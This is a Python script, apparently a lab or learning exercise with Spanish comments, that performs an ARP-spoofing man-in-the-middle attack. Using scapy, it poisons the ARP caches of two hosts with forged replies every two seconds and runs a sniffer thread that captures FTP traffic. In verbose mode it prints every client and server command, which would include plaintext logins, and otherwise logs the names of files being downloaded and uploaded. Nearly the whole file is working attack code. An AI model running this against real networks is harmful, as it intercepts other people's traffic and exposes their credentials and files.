#!/usr/bin/env python3

import argparse
import ipaddress
import sys
import os

# arp -a        muestra tabla arp
# ip neigh      mas limpio
# ip addr       muestra ip y mac
# ping          manda una senal y contesta (ahora se conocen)

# ARP           (Address Resolution Protocol)

# --- Colores ANSI ---
class C:
    BLUE = "\033[94m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    RED = "\033[91m"
    CYAN = "\033[96m"
    RESET = "\033[0m"

# --- Parser de argumentos ---
def arg_parser() -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Packet sender for IPv4 only")
    parser.add_argument("IP_src")
    parser.add_argument("MAC_src")
    parser.add_argument("IP_target")
    parser.add_argument("MAC_target")
    parser.add_argument("-v", "--verbose", action="store_true", help="show all FTP traffic")
    args = parser.parse_args()

    try:
        ipaddress.IPv4Address(args.IP_src)
        ipaddress.IPv4Address(args.IP_target)
    except ipaddress.AddressValueError:
        print("Error: Only IPv4 addresses are allowed.")
        exit(1)

    print(f"Source IP: {C.CYAN}{args.IP_src}{C.RESET}, Source MAC: {C.YELLOW}{args.MAC_src}{C.RESET}")
    print(f"Target IP: {C.CYAN}{args.IP_target}{C.RESET}, Target MAC: {C.YELLOW}{args.MAC_target}{C.RESET}")

    return args


from scapy.all import ARP, Ether, sendp, sniff, TCP, Raw, IP
import time

def toggle_forwarding(state: int):
    status = "ACTIVADO" if state == 1 else "DESACTIVADO"
    print(f"[*] IP Forwarding {status}")


def spoof(target_ip, target_mac, fake_ip):
    packet = Ether(dst=target_mac) / ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=fake_ip
    )
    sendp(packet, verbose=False)


def restore(dest_ip, dest_mac, src_ip, src_mac):
    print(f"[*] Restaurando ARP para {dest_ip}...")
    packet = Ether(dst=dest_mac) / ARP(
        op=2,
        pdst=dest_ip,
        hwdst=dest_mac,
        psrc=src_ip,
        hwsrc=src_mac
    )
    sendp(packet, count=4, verbose=False)


# Comandos que indican transferencia de archivo
FILE_COMMANDS = {"RETR", "STOR"}

seen = set()

def ftp_sniffer(packet, verbose: bool):
    if packet.haslayer(TCP) and packet.haslayer(Raw):
        if packet[TCP].dport == 21 or packet[TCP].sport == 21:
            payload = packet[Raw].load.decode("utf-8", errors="ignore").strip()
            if not payload:
                return
            key = (packet[IP].src, packet[IP].dst, packet[TCP].sport, packet[TCP].dport, payload)
            '''if key in seen:
                return'''
            seen.add(key)

            is_client = packet[TCP].dport == 21
            command = payload.split()[0] if payload.split() else ""

            if verbose:
                # Mostrar todo
                if is_client:
                    print(f"{C.CYAN}[FTP CLIENT] {packet[IP].src}: {payload}{C.RESET}")
                else:
                    print(f"{C.YELLOW}[FTP SERVER] {packet[IP].src}: {payload}{C.RESET}")
            else:
                # Solo mostrar nombres de archivos
                if is_client and command in FILE_COMMANDS:
                    parts = payload.split()
                    filename = parts[1] if len(parts) > 1 else "?"
                    action = "downloading" if command == "RETR" else "uploading"
                    print(f"{C.CYAN}[FTP] {packet[IP].src} is {action}: {filename}{C.RESET}")


def start_sniffer(verbose: bool):
    sniff(filter="tcp port 21", prn=lambda p: ftp_sniffer(p, verbose), store=False)


import threading


def main():
    args = arg_parser()

    toggle_forwarding(1)

    print(f"\n{C.BLUE}[+] Iniciando ataque ARP Spoofing...{C.RESET}")
    print(f"Objetivo A: {args.IP_src} <--> Objetivo B: {args.IP_target}\n")

    try:
        sniffer_thread = threading.Thread(target=start_sniffer, args=(args.verbose,), daemon=True)
        sniffer_thread.start()

        while True:
            spoof(args.IP_src, args.MAC_src, args.IP_target)
            spoof(args.IP_target, args.MAC_target, args.IP_src)
            time.sleep(2)

    except KeyboardInterrupt:
        print(f"\n{C.YELLOW}[!] Deteniendo ataque...{C.RESET}")
        restore(args.IP_src, args.MAC_src, args.IP_target, args.MAC_target)
        restore(args.IP_target, args.MAC_target, args.IP_src, args.MAC_src)
        toggle_forwarding(0)
        print(f"{C.GREEN}[V] Limpieza completada. Saliendo.{C.RESET}")

if __name__ == "__main__":
    main()